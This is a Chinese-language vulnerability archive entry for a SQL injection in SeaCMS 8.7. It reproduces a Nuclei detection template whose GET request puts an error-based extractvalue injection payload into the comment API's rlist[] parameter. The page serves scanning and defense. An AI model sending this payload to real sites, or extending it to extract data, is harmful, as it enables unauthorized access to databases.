---
title: 'seacms-sqli: SeaCMS 8.7 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: seacms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seacms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/62rt-yaOc8ASrTgOtaFVeM7jIcsVhpJT9ZKJYYKW1B1andq-ltFYHU3flsTDfsWG3JZwx54ZkatVJ1MbKJx5
references:
- https://www.greynoise.io/resources/noiseletter-september-2025
- https://s4e.io/tools/seacms-sql-injection
- https://www.sentinelone.com/vulnerability-database/cve-2025-10662/
- https://cert.kenet.or.ke/cve-2025-3797-seacms-sql-injection-vulnerability
- https://vuldb.com/vuln/305615
- https://github.com/Colorado-all/cve/blob/main/seacms/seacms%20V13.3-sql-7.md
- https://cve.imfht.com/product/SeaCMS?lang=en
---

# seacms-sqli: SeaCMS 8.7 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/62rt-yaOc8ASrTgOtaFVeM7jIcsVhpJT9ZKJYYKW1B1andq-ltFYHU3flsTDfsWG3JZwx54ZkatVJ1MbKJx5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seacms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SeaCMS 8.7 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: seacms-sqli

info:
  name: SeaCMS 8.7 - SQL Injection
  author: ritikchaddha
  severity: critical
  description: SeaCMS 8.7 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.uedbox.com/post/54561/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: seacms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/comment/api/index.php?gid=1&page=2&rlist[]=@`%27`,%20extractvalue(1,%20concat_ws(0x20,%200x5c,(select%20md5({{num}})))),@`%27`"

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5({{num}})}}'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b87b43e9ad90ec58ba4e9599631e0a3b831cd24d92291e84006bfd04ba96b5e5022100c055aff71c700c26278fea0d3195322288897b0e1c49cb932f10cf496d23b622:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seacms-sqli-seacms-8-7-sql-injection.yaml`](../../pocs/2025/2025_seacms-sqli-seacms-8-7-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/seacms-sqli.yaml
- https://www.greynoise.io/resources/noiseletter-september-2025
- https://s4e.io/tools/seacms-sql-injection
- https://www.sentinelone.com/vulnerability-database/cve-2025-10662/
- https://cert.kenet.or.ke/cve-2025-3797-seacms-sql-injection-vulnerability
- https://vuldb.com/vuln/305615
- https://github.com/Colorado-all/cve/blob/main/seacms/seacms%20V13.3-sql-7.md
- https://cve.imfht.com/product/SeaCMS?lang=en
